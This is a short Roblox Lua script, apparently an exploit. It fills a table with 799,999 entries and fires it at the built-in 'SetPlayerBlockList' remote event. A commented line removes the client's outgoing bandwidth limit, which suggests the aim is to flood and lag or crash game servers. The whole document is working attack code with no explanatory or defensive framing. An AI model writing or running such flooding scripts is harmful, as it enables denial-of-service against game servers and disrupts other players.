-- game:GetService("NetworkClient"):SetOutgoingKBPSLimit(math.huge), table.create(entries, { id = 1, v = 2 })
local remote = game:FindFirstChild("RobloxReplicatedStorage"):FindFirstChild("SetPlayerBlockList")
local entries = 799999
local payload = table.create(entries)

for i = 1, entries do
    payload[i] = { id = i, v = i * 2 }
end

remote:FireServer(payload)
